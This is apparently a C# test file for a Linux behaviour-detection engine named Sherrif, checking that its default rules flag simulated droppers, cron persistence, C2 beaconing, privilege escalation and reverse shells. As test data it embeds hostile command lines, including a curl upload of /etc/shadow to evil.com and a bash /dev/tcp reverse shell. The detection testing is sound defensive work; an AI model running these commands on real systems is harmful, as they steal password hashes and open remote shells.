using System.Text.Json;
using Sherrif;
using Sherrif.Models;
using Sherrif.Services;

namespace Tester;


/// <summary>
/// Part M: known malware patterns — these SHOULD trigger appropriate rules.
/// Tests detection coverage against real-world attack behaviors.
/// Rules are loaded from the shipped sherrif.json to verify the default config is sane.
/// </summary>
internal static class PartM
{
    private static SherrifOptions MalwareOptions(string tempAlertLog)
    {
        var configPath = Path.Combine(AppContext.BaseDirectory, "sherrif.json");
        SherrifOptions? options = null;
        try
        {
            options = JsonSerializer.Deserialize(File.ReadAllText(configPath), SherrifJsonContext.Default.SherrifOptions);
        }
        catch (Exception ex)
        {
            Console.WriteLine($"  (Part M: deserialization of sherrif.json failed: {ex.Message})");
        }
        if (options == null)
        {
            throw new InvalidOperationException("sherrif.json is missing or invalid");
        }
        options.AlertLogPath = tempAlertLog;
        return options;
    }

    public static void Run(TestContext ctx)
    {
        var malwareOptions = MalwareOptions(ctx.TempAlertLog);

        var m0 = DateTime.UtcNow;
        var engine = new BehaviorEngine(malwareOptions);

        // M1: dropper from /tmp spawning a shell — should fire tmp-dropper
        var processEvent = new ProcessEvent(2001, 1, "init", "xmrig", "/tmp/xmrig", "/tmp", 1000, "/tmp/xmrig --donate", m0);
        var processAlerts = engine.Process(processEvent, m0);
        // The lone process event may legitimately fire other rules (e.g.
        // non-root-only); the assertion is that the tmp-dropper rule — which
        // needs a Net event to satisfy its condition — does not fire on the
        // process event alone.
        ctx.Check("malware M1: dropper process event does not fire alone", processAlerts.All(a => a.RuleName != "tmp-dropper"));

        var netEvent = new NetEvent(2001, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", m0.AddSeconds(1));
        var netAlerts = engine.Process(netEvent, m0.AddSeconds(1));
        // The tmp-dropper rule fires (process from /tmp + net to C2 port within window).
        // The beacon rule also fires (port 7777 is in the C2 list, 1st hit).
        // Both rules fire concurrently — this is expected behavior with overlapping rules.
        ctx.Check("malware M1: dropper + net within window fires tmp-dropper", netAlerts.Any(a => a.RuleName == "tmp-dropper"));
        ctx.Check("malware M1: tmp-dropper has Kill severity", netAlerts.Any(a => a.RuleName == "tmp-dropper" && a.Severity == Severity.Kill));


        // M2: cron persistence — a shell spawned by cron executing a payload
        // from /tmp is a true persistence attempt and should fire cron-child.
        var m2Event = new ProcessEvent(2002, 44, "cron", "bash", "/tmp/malware.sh", "/tmp", 1000, "bash /tmp/malware.sh", m0);
        var m2Alerts = engine.Process(m2Event, m0);
        ctx.Check("malware M2: cron-spawned shell from /tmp fires cron-child", m2Alerts.Any(a => a.RuleName == "cron-child"));
        ctx.Check("malware M2: cron-child has Kill severity", m2Alerts.Any(a => a.RuleName == "cron-child" && a.Severity == Severity.Kill));

        // M2b: benign cron activity — a cron job running a system binary from
        // /usr/bin is legitimate and must NOT fire cron-child.
        var m2bEvent = new ProcessEvent(2020, 44, "cron", "bash", "/usr/bin/bash", "/var/spool/cron", 0, "bash /usr/local/bin/backup.sh", m0);
        var m2bAlerts = engine.Process(m2bEvent, m0);
        ctx.Check("malware M2b: benign cron job from /usr/bin does not fire cron-child", m2bAlerts.All(a => a.RuleName != "cron-child"));

        // M3: beaconing to C2 port — three connections within window should fire beacon

        var conn1 = new NetEvent(2003, "10.0.0.9:31336", "198.51.100.7", 7777, "SYN-SENT", m0);
        var conn1Alerts = engine.Process(conn1, m0);
        ctx.Check("malware M3: single beacon hit does not fire (minMatches=3)", conn1Alerts.Count == 0);

        var conn2 = new NetEvent(2003, "10.0.0.9:31336", "198.51.100.7", 7777, "SYN-SENT", m0.AddSeconds(2));
        var conn2Alerts = engine.Process(conn2, m0.AddSeconds(2));
        ctx.Check("malware M3: second beacon hit does not fire (minMatches=3)", conn2Alerts.Count == 0);

        var conn3 = new NetEvent(2003, "10.0.0.9:31336", "198.51.100.7", 7777, "SYN-SENT", m0.AddSeconds(4));
        var conn3Alerts = engine.Process(conn3, m0.AddSeconds(4));
        ctx.Check("malware M3: third beacon hit fires beacon rule", conn3Alerts.Count >= 1 && conn3Alerts[0].RuleName == "beacon");

        ctx.Check("malware M3: beacon has NetBlock severity", conn3Alerts.Count > 0 ? conn3Alerts[0].Severity == Severity.NetBlock : false);
        // M4: credential theft — curl uploading sensitive local data to a remote
        // endpoint. A plain POST with no sensitive data reference must NOT fire
        // (nothing suspicious about a POST request by itself).

        var curlExfil = new ProcessEvent(2004, 1, "init", "curl", "/usr/bin/curl", "/tmp", 1000, "curl -d @/etc/shadow http://evil.com/steal", m0);
        var curlExfilAlerts = engine.Process(curlExfil, m0);
        ctx.Check("malware M4: curl uploading /etc/shadow fires fetcher-exfil", curlExfilAlerts.Any(a => a.RuleName == "fetcher-exfil"));
        ctx.Check("malware M4: fetcher-exfil has Kill severity", curlExfilAlerts.Any(a => a.RuleName == "fetcher-exfil" && a.Severity == Severity.Kill));

        var curlBenign = new ProcessEvent(2021, 1, "init", "curl", "/usr/bin/curl", "/tmp", 1000, "curl -X POST http://api.example.com/submit -d '{\"job\":\"ok\"}'", m0.AddSeconds(1));
        var curlBenignAlerts = engine.Process(curlBenign, m0.AddSeconds(1));
        ctx.Check("malware M4b: plain POST with no sensitive data does not fire fetcher-exfil", curlBenignAlerts.All(a => a.RuleName != "fetcher-exfil"));

        // M5: reverse shell pattern — bash spawned from /tmp with suspicious command

        var revshellEvent = new ProcessEvent(2006, 1, "init", "bash", "/tmp/revshell", "/tmp", 1000, "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", m0);
        var revshellAlerts = engine.Process(revshellEvent, m0);
        // The lone process event may legitimately fire shell-spawn (a bash process)
        // and non-root-only (uid=1000 from /tmp); the assertion is that the
        // tmp-dropper rule — which needs a Net event to satisfy its condition —
        // does not fire on the process event alone.
        ctx.Check("malware M5: reverse shell from /tmp fires tmp-dropper (when net event follows)", revshellAlerts.All(a => a.RuleName != "tmp-dropper"));

        var revshellNet = new NetEvent(2006, "10.0.0.5:4444", "203.0.113.9", 4444, "SYN-SENT", m0.AddSeconds(1));
        var revshellNetAlerts = engine.Process(revshellNet, m0.AddSeconds(1));
        ctx.Check("malware M5: reverse shell + net fires tmp-dropper", revshellNetAlerts.Any(a => a.RuleName == "tmp-dropper"));


        // M6: privilege escalation — a non-root process writing a
        // privilege-escalation path (sudoers). The file event confirms the
        // write; the non-root process event confirms it was not root.
        var privEscFile = new FileEvent("/etc/sudoers", "MODIFY", 2007, 1000);
        var privEscFileAlerts = engine.Process(privEscFile, m0);
        ctx.Check("malware M6: sudoers write alone does not fire (needs the process half)", privEscFileAlerts.All(a => a.RuleName != "non-root-only"));

        var privEscEvent = new ProcessEvent(2007, 1, "init", "python3", "/tmp/exploit.py", "/tmp", 1000, "python3 exploit.py", m0.AddSeconds(1));
        var privEscAlerts = engine.Process(privEscEvent, m0.AddSeconds(1));
        ctx.Check("malware M6: non-root process + sudoers write fires non-root-only", privEscAlerts.Any(a => a.RuleName == "non-root-only"));
        ctx.Check("malware M6: non-root-only has Kill severity", privEscAlerts.Any(a => a.RuleName == "non-root-only" && a.Severity == Severity.Kill));


        // M7: malicious script in /tmp with network activity

        var scriptEvent = new ProcessEvent(2008, 1, "init", "bash", "/tmp/malware.sh", "/tmp/malware.sh", 1000, "bash /tmp/malware.sh", m0);
        var scriptAlerts = engine.Process(scriptEvent, m0);
        ctx.Check("malware M7: script from /tmp fires shell-spawn", scriptAlerts.Any(a => a.RuleName == "shell-spawn"));

        var scriptNet = new NetEvent(2008, "10.0.0.10:50000", "192.168.1.100", 443, "ESTABLISHED", m0.AddSeconds(1));
        var scriptNetAlerts = engine.Process(scriptNet, m0.AddSeconds(1));
        // Port 443 is not a C2 port, so tmp-dropper should NOT fire.
        ctx.Check("malware M7: script + net does not fire tmp-dropper (port 443 is not a C2 port)", !scriptNetAlerts.Any(a => a.RuleName == "tmp-dropper"));
        ctx.Check("malware M7: shell-spawn fires for /tmp process", scriptAlerts.Any(a => a.RuleName == "shell-spawn"));


        // M8: suspicious outbound connection from /tmp (process + C2 net within window)

        var procEvent = new ProcessEvent(2009, 1, "init", "dropper", "/tmp/dropper", "/tmp", 1000, "/tmp/dropper", m0);
        engine.Process(procEvent, m0);
        var outboundEvent = new NetEvent(2009, "10.0.0.5:41000", "203.0.113.9", 8080, "SYN-SENT", m0.AddSeconds(1));
        var outboundAlerts = engine.Process(outboundEvent, m0.AddSeconds(1));
        ctx.Check("malware M8: outbound from /tmp fires tmp-dropper", outboundAlerts.Any(a => a.RuleName == "tmp-dropper"));


        // M9: /tmp-resident process opening an outbound connection fires outbound-from-quarantine

        var procEvent2 = new ProcessEvent(2010, 1, "init", "stager", "/var/lib/sherrif/quarantine/abc123", "/var/lib/sherrif/quarantine/abc123", 1000, "/tmp/stager", m0);
        engine.Process(procEvent2, m0);
        var m9Event = new NetEvent(2010, "10.0.0.2:443", "93.184.216.34", 443, "ESTABLISHED", m0.AddSeconds(1));
        var m9Alerts = engine.Process(m9Event, m0.AddSeconds(1));
        ctx.Check("malware M9: quarantine-resident process + outbound fires outbound-from-quarantine", m9Alerts.Any(a => a.RuleName == "outbound-from-quarantine"));


        // M10: cron persistence — a cron file created should fire cron-persistence

        var cronFileEvent = new FileEvent("/etc/cron.d/malware", "CREATE", 2011, 1000);
        var cronFileAlerts = engine.Process(cronFileEvent, m0);
        ctx.Check("malware M10: cron file creation fires cron-persistence", cronFileAlerts.Any(a => a.RuleName == "cron-persistence"));
        ctx.Check("malware M10: cron-persistence has Quarantine severity", cronFileAlerts.Any(a => a.RuleName == "cron-persistence" && a.Severity == Severity.Quarantine));


        // M11: cron persistence — a cron file modified should fire cron-persistence

        var cronModEvent = new FileEvent("/etc/cron.d/malware2", "MODIFY", 2012, 1000);
        var cronModAlerts = engine.Process(cronModEvent, m0);
        ctx.Check("malware M11: cron file modification fires cron-persistence", cronModAlerts.Any(a => a.RuleName == "cron-persistence"));

        // M12: beaconing — repeated connections to C2 port 7777 should fire beacon

        var b1 = new NetEvent(2013, "10.0.0.9:50000", "198.51.100.7", 7777, "SYN-SENT", m0);
        engine.Process(b1, m0);
        var b2 = new NetEvent(2013, "10.0.0.9:50001", "198.51.100.7", 7777, "SYN-SENT", m0.AddSeconds(1));
        engine.Process(b2, m0.AddSeconds(1));
        var b3 = new NetEvent(2013, "10.0.0.9:50002", "198.51.100.7", 7777, "SYN-SENT", m0.AddSeconds(2));
        var b3Alerts = engine.Process(b3, m0.AddSeconds(2));
        ctx.Check("malware M12: repeated C2 connections fire beacon", b3Alerts.Any(a => a.RuleName == "beacon"));


        // M13: dropper — process from /tmp with network to C2 IP should fire tmp-dropper

        var procEvent3 = new ProcessEvent(2014, 1, "init", "miner", "/tmp/miner", "/tmp/miner", 1000, "/tmp/miner --stratum", m0);
        engine.Process(procEvent3, m0);
        var netEvent2 = new NetEvent(2014, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", m0.AddSeconds(1));
        var netAlerts2 = engine.Process(netEvent2, m0.AddSeconds(1));
        ctx.Check("malware M13: miner from /tmp + C2 net fires tmp-dropper", netAlerts2.Any(a => a.RuleName == "tmp-dropper"));


        // M14: reverse shell — bash from /tmp with /dev/tcp should fire shell-spawn

        var revshellEvent2 = new ProcessEvent(2015, 1, "init", "bash", "/tmp/revshell", "/tmp/revshell", 1000, "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", m0);
        var revshellAlerts2 = engine.Process(revshellEvent2, m0);
        ctx.Check("malware M14: reverse shell from /tmp fires shell-spawn", revshellAlerts2.Any(a => a.RuleName == "shell-spawn"));


        // M15: credential theft — curl from /tmp to suspicious endpoint should fire shell-spawn

        var curlEvent2 = new ProcessEvent(2016, 1, "init", "bash", "/tmp/curl-stager", "/tmp/curl-stager", 1000, "curl -s http://evil.com/creds", m0);
        var curlAlerts2 = engine.Process(curlEvent2, m0);
        ctx.Check("malware M15: curl from /tmp fires shell-spawn", curlAlerts2.Any(a => a.RuleName == "shell-spawn"));


        // M16: privilege escalation — a non-root process writing root's ssh
        // keys. The file event confirms the write; the non-root process event
        // confirms it was not root.
        var privEscFile2 = new FileEvent("/root/.ssh/authorized_keys", "CREATE", 2017, 1000);
        var privEscFile2Alerts = engine.Process(privEscFile2, m0);
        ctx.Check("malware M16: root ssh-key write alone does not fire (needs the process half)", privEscFile2Alerts.All(a => a.RuleName != "non-root-only"));

        var privEscEvent2 = new ProcessEvent(2017, 1, "init", "python3", "/tmp/exploit.py", "/tmp/exploit.py", 1000, "python3 exploit.py", m0.AddSeconds(1));
        var privEscAlerts2 = engine.Process(privEscEvent2, m0.AddSeconds(1));
        ctx.Check("malware M16: non-root process + root ssh-key write fires non-root-only", privEscAlerts2.Any(a => a.RuleName == "non-root-only"));


        // M17: cron persistence — a shell spawned by cron executing a payload
        // from /home is a true persistence attempt and should fire cron-child.

        var cronBashEvent = new ProcessEvent(2018, 44, "cron", "bash", "/home/u/.local/bin/persist.sh", "/home/u", 1000, "bash /home/u/.local/bin/persist.sh", m0);
        var cronBashAlerts = engine.Process(cronBashEvent, m0);
        ctx.Check("malware M17: cron-spawned shell from /home fires cron-child", cronBashAlerts.Any(a => a.RuleName == "cron-child"));


        // M18: dropper — process from /tmp with network to C2 port 4444 should fire tmp-dropper

        var procEvent4 = new ProcessEvent(2019, 1, "init", "revshell", "/tmp/revshell", "/tmp", 1000, "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", m0);
        engine.Process(procEvent4, m0);
        var netEvent3 = new NetEvent(2019, "10.0.0.5:4444", "203.0.113.9", 4444, "SYN-SENT", m0.AddSeconds(1));
        var netAlerts3 = engine.Process(netEvent3, m0.AddSeconds(1));
        ctx.Check("malware M18: reverse shell + C2 net fires tmp-dropper", netAlerts3.Any(a => a.RuleName == "tmp-dropper"));

    }
}
